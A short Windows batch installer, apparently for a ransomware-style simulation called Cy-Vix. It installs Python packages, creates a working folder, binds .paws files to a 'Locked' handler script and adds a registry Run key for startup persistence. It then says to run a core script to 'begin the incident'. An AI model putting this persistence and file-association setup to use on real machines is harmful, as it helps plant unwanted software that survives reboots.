@echo off
echo [!] Installing Dependencies...
pip install -r requirements.txt

echo [!] Setting up C:\The_Fox_Den...
mkdir C:\The_Fox_Den

echo [!] Creating File Association for .paws...
assoc .paws=CyVix.Locked
ftype CyVix.Locked=python.exe "%cd%\CyVix_Pet.py" "%%1"

echo [!] Adding Cy-Vix to Startup...
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "CyVix" /t REG_SZ /d "python.exe %cd%\CyVix_Pet.py" /f

echo [!] Done. Run CyVix_Core.py to begin the incident.
pause